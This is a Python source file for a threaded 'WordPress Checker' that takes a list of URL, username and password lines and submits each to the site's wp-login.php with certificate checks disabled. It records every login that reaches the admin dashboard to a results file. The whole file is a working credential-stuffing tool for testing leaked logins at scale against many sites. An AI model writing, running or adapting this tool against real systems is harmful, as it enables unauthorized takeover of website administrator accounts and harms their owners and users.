import sys
import io

# Set UTF-8 encoding for stdout to handle Unicode characters
if sys.platform == "win32":
    sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8', errors='replace')
    sys.stderr = io.TextIOWrapper(sys.stderr.buffer, encoding='utf-8', errors='replace')

import requests
import json
import time
import argparse
import threading
from concurrent.futures import ThreadPoolExecutor
from colorama import init, Fore, Style
from termcolor import colored
import os

# Configuration constants
REQUEST_TIMEOUT = 30  # seconds
MAX_RETRIES = 2
RETRY_DELAY = 1  # seconds

requests.urllib3.disable_warnings()
init(autoreset=True)

pause_event = threading.Event()
pause_event.set()

# Global counters for statistics
processed_count = 0
success_count = 0
fail_count = 0
total_count = 0
stats_lock = threading.Lock()

def check_update():
    import subprocess
    try:
        response = requests.get("https://raw.githubusercontent.com/TrixSec/cpanel-checker/main/VERSION")
        response.raise_for_status()
        latest_version = response.text.strip()

        if WORDPRESS_CHECKER_VERSION != latest_version:
            print(colored(f"[•] New version available: {latest_version}. Updating...", 'yellow'))
            
            # Ask for confirmation before updating
            confirm = input(colored("Do you want to update? (y/n): ", 'yellow'))
            if confirm.lower() != 'y':
                print(colored("Update cancelled.", 'yellow'))
                return
                
            try:
                subprocess.run(['git', 'reset', '--hard', 'HEAD'], check=True, capture_output=True)
                subprocess.run(['git', 'pull'], check=True, capture_output=True)
                with open('VERSION', 'w') as version_file:
                    version_file.write(latest_version)
                print(colored("[•] Update completed. Please rerun wordpress-checker.py.", 'green'))
            except subprocess.CalledProcessError as e:
                print(colored(f"[×] Git error during update: {e}", 'red'))
                return
            except IOError as e:
                print(colored(f"[×] Failed to write VERSION file: {e}", 'red'))
                return

        print(colored(f"[•] You are using the latest version: {latest_version}.", 'green'))
    except requests.RequestException as e:
        print(colored(f"[×] Error fetching the latest version: {e}. Please check your internet connection.", 'red'))

WORDPRESS_CHECKER_VERSION = "1.0"

AUTHOR = "Trix Cyrus"

COPYRIGHT = "Copyright © 2024 Trixsec Org"

def print_banner():
    banner = r"""
    __        __            ____                      ____ _               _
    \ \      / /__ _ __ __/ __ \_ __ ___  ___ ___  / ____| |__   ___  ___| | _____ _ __
     \ \ /\ / / _ \ '__/ __/ __/ | '__/ _ \/ __/ __| |    | '_ \ / _ \/ __| |/ / _ \ '__|
      \ V  V /  __/ | / /_/ (__ | | |  __/ (__\__ \ |____| | | |  __/ (__|   <  __/ |
       \_/\_/ \___|_|  \__\__) |_|_|\___|\___|___/\_____|_| |_|\___|\___|_|\_\___|_|
    """
    print(colored(banner, 'cyan'))
    print(colored(f"WordPress Checker Version: {WORDPRESS_CHECKER_VERSION}", 'yellow'))
    print(colored(f"Made by {AUTHOR}", 'yellow'))
    print(colored(COPYRIGHT, 'yellow'))



def check_wordpress_login(url, username, password, output_file):
    """Check WordPress login credentials."""
    global processed_count, success_count, fail_count

    while not pause_event.is_set():
        time.sleep(0.1)

    last_error = None

    # Ensure URL ends with /
    if not url.endswith('/'):
        url = url + '/'

    # Retry logic
    for attempt in range(MAX_RETRIES + 1):
        s = requests.Session()
        try:
            # Step 1: Get login page to verify it's WordPress
            login_url = f"{url}wp-login.php"
            resp = s.get(login_url, timeout=REQUEST_TIMEOUT, verify=False, allow_redirects=True)

            if resp.status_code != 200:
                raise Exception(f"HTTP {resp.status_code}")

            # Check if it's a WordPress login page
            if "wp-login" not in resp.text and "wordpress" not in resp.text.lower():
                raise Exception("Not a WordPress site")

            # Step 2: Attempt login
            login_data = {
                "log": username,
                "pwd": password,
                "wp-submit": "Log In",
                "redirect_to": f"{url}wp-admin/",
                "testcookie": "1"
            }

            resp = s.post(
                login_url,
                data=login_data,
                timeout=REQUEST_TIMEOUT,
                verify=False,
                allow_redirects=True
            )

            if resp.status_code != 200:
                raise Exception(f"Login HTTP {resp.status_code}")

            # Step 3: Check if login was successful
            # Successful login redirects to wp-admin or dashboard
            if "wp-admin" in resp.url or "wp-admin" in resp.text:
                # Verify by checking for admin page content
                if "wordpress" in resp.text.lower() or "dashboard" in resp.text.lower():
                    with stats_lock:
                        success_count += 1
                        processed_count += 1
                        current_processed = processed_count

                    print(Fore.GREEN + f"[SUCCESS] {current_processed}/{total_count} --> {url} | User: {username}")
                    with open(output_file, "a", encoding="utf-8") as success_log:
                        success_log.write(f"{url}|{username}|{password}\n")
                    return
                else:
                    raise Exception("Login redirect but admin panel not accessible")
            else:
                # Check for login error messages
                if "invalid" in resp.text.lower() or "incorrect" in resp.text.lower() or "error" in resp.text.lower():
                    raise Exception("Invalid credentials")
                else:
                    raise Exception("Login failed - unknown reason")

        except requests.exceptions.Timeout:
            last_error = "Timeout"
        except requests.exceptions.ConnectionError:
            last_error = "Connection error"
        except Exception as e:
            last_error = str(e)
        finally:
            s.close()

        # Wait before retry
        if attempt < MAX_RETRIES:
            time.sleep(RETRY_DELAY)

    # All retries failed
    with stats_lock:
        fail_count += 1
        processed_count += 1
        current_processed = processed_count
    print(Fore.RED + f"[FAILED] {current_processed}/{total_count} --> {url} | Error: {last_error}")
    time.sleep(0.05)

def handle_ctrl_c(signum, frame):
    """Handle CTRL+C and pause all threads."""
    global pause_event
    pause_event.clear()
    print(Fore.YELLOW + "\nCTRL+C detected!")
    while True:
        choice = input(Fore.CYAN + Style.BRIGHT + "[e]xit or [r]esume? ").strip().lower()
        if choice == 'e':
            print(Fore.RED + "Exiting...")
            sys.exit(0)
        elif choice == 'r':
            print(Fore.GREEN + "Resuming...")
            pause_event.set()
            break
        else:
            print(Fore.YELLOW + "Invalid choice. Please enter 'e' or 'r'.")

def sanitize_list(lines):
    """Sanitize and clean up the credential list"""
    sanitized = []
    invalid_count = 0
    duplicates_removed = 0
    seen = set()

    for line_num, line in enumerate(lines, 1):
        original_line = line.strip()
        if not original_line:
            continue

        # Basic format validation
        parts = original_line.split('|')
        if len(parts) != 3:
            invalid_count += 1
            continue

        url, username, password = [part.strip() for part in parts]

        # Check for empty fields
        if not url or not username or not password:
            invalid_count += 1
            continue

        # Basic URL validation
        if not (url.startswith('http://') or url.startswith('https://')):
            url = 'https://' + url  # Auto-add https if missing

        # Remove duplicates
        credential_key = f"{url}|{username}|{password}"
        if credential_key in seen:
            duplicates_removed += 1
            continue

        seen.add(credential_key)
        sanitized.append((url, username, password))

    return sanitized, invalid_count, duplicates_removed

def create_sanitized_file(input_file, sanitized_credentials, invalid_count, duplicates_removed):
    """Create a sanitized version of the input file"""
    try:
        # Generate sanitized filename
        base_name = os.path.splitext(input_file)[0]
        extension = os.path.splitext(input_file)[1]
        sanitized_filename = f"{base_name}_sanitized{extension}"

        # Write sanitized file
        with open(sanitized_filename, 'w', encoding="utf-8") as f:
            for url, username, password in sanitized_credentials:
                f.write(f"{url}|{username}|{password}\n")

        print(Fore.GREEN + f"✓ Created sanitized file: {sanitized_filename}")
        print(Fore.CYAN + f"  • Removed {invalid_count} invalid lines")
        print(Fore.CYAN + f"  • Removed {duplicates_removed} duplicates")
        print(Fore.CYAN + f"  • Total credentials: {len(sanitized_credentials)}")

        return sanitized_filename
    except Exception as e:
        print(Fore.RED + f"✗ Failed to create sanitized file: {e}")
        return None

def main():
    """Main function."""
    parser = argparse.ArgumentParser(
        description="WordPress Checker",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter
    )
    parser.add_argument("--file", required=True, help="Input file containing WordPress credentials list.")
    parser.add_argument("-o", default=None, help="Output file to save results.")
    parser.add_argument("--threads", type=int, default=10, help="Number of threads to use.")
    parser.add_argument("--check-updates", action="store_true", help="Check for updates.")
    parser.add_argument("--sanitize-only", action="store_true", help="Only sanitize the input file without scanning.")
    parser.add_argument("--auto-sanitize", action="store_true", help="Automatically create and use sanitized version of input file.")

    args = parser.parse_args()

    if args.check_updates:
        check_update()
        sys.exit(0)

    input_file = args.file
    output_file = args.o or f"{input_file}_success.txt"

    try:
        with open(input_file, 'r', encoding="utf-8") as f:
            raw_lines = f.readlines()
    except FileNotFoundError:
        print(Fore.RED + f"Error: File '{input_file}' not found.")
        sys.exit(1)

    total_lines = len(raw_lines)

    # Sanitize the list
    sanitized_credentials, invalid_count, duplicates_removed = sanitize_list(raw_lines)
    valid_lines = len(sanitized_credentials)

    print(Fore.CYAN + "="*60)
    print(Fore.CYAN + "FILE ANALYSIS & SANITIZATION")
    print(Fore.CYAN + "="*60)
    print(Fore.WHITE + f"Total lines read: {total_lines}")
    print(Fore.GREEN + f"Valid credentials: {valid_lines}")
    print(Fore.YELLOW + f"Invalid format: {invalid_count}")
    print(Fore.MAGENTA + f"Duplicates removed: {duplicates_removed}")
    print(Fore.CYAN + f"Will process: {valid_lines} credentials")
    print(Fore.CYAN + "="*60)

    # Handle sanitization-only mode
    if args.sanitize_only:
        create_sanitized_file(input_file, sanitized_credentials, invalid_count, duplicates_removed)
        sys.exit(0)

    # Auto-sanitize mode
    if args.auto_sanitize and (invalid_count > 0 or duplicates_removed > 0):
        print(Fore.YELLOW + "⚠ Issues found in input file. Auto-sanitizing...")
        sanitized_file = create_sanitized_file(input_file, sanitized_credentials, invalid_count, duplicates_removed)
        if sanitized_file:
            input_file = sanitized_file
            print(Fore.GREEN + f"✓ Using sanitized file: {input_file}")
        print()

    # Show warning if issues found but not auto-sanitizing
    if not args.auto_sanitize and (invalid_count > 0 or duplicates_removed > 0):
        print(Fore.YELLOW + "⚠ Issues found in input file. Consider using --auto-sanitize or --sanitize-only")
        print()

    if not sanitized_credentials:
        print(Fore.RED + "Error: No valid credentials found in input file.")
        sys.exit(1)

    urls = sanitized_credentials

    global total_count
    total_count = len(urls)

    print_banner()
    print(Fore.CYAN + f"Starting WordPress checker with {total_count} credentials using {args.threads} threads...")
    print(Fore.CYAN + f"Results will be saved to: {output_file}")
    print()

    import signal
    signal.signal(signal.SIGINT, handle_ctrl_c)

    with ThreadPoolExecutor(max_workers=args.threads) as executor:
        futures = [executor.submit(check_wordpress_login, url, username, password, output_file) for url, username, password in urls]

        # Wait for all tasks to complete
        for future in futures:
            future.result()

    # Print final statistics
    print()
    print(Fore.CYAN + "="*60)
    print(Fore.CYAN + "SCANNING COMPLETE")
    print(Fore.CYAN + "="*60)
    print(Fore.GREEN + f"Successful logins: {success_count}")
    print(Fore.RED + f"Failed logins: {fail_count}")
    print(Fore.YELLOW + f"Total processed: {processed_count}")
    rate = (success_count / total_count * 100) if total_count > 0 else 0.0
    print(Fore.CYAN + f"Success rate: {rate:.1f}%")
    print(Fore.CYAN + f"Results saved to: {output_file}")
    print(Fore.CYAN + "="*60)

if __name__ == "__main__":
    main()
